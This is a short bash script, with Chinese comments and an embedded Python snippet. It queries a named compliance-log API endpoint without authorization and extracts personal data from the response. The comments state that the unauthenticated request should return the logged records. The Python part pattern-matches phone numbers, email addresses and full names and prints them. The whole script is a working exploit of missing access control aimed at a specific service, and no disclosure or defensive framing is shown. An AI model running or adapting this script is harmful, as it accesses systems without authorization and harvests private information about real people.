#!/bin/bash
# 匿名读取合规日志并提取 PII（10s 间隔采样）
U="https://ai-server.tipranks.com/api/compliance-demo/compliance-demo/log"
curl -sS -D - -o log.json "$U"   # 关键：不带 Authorization，应返回 200 且 body 含 rows[].released
python3 - <<'PY'
import json,re
d=json.load(open('log.json'))
seen=set()
for r in d['rows']:
    s=r.get('released') or ''
    for m in re.finditer(r'\+?1?[\s\-]?\(?\d{3}\)?[\s\-]?\d{3}[\s\-]\d{4}|[\w.\-]+@[\w.\-]+\.\w+|\*\*Full name:\*\*\s*[^*\n]+', s):
        if m.group(0) not in seen:
            seen.add(m.group(0)); print(r['log_id'][:12], m.group(0))
PY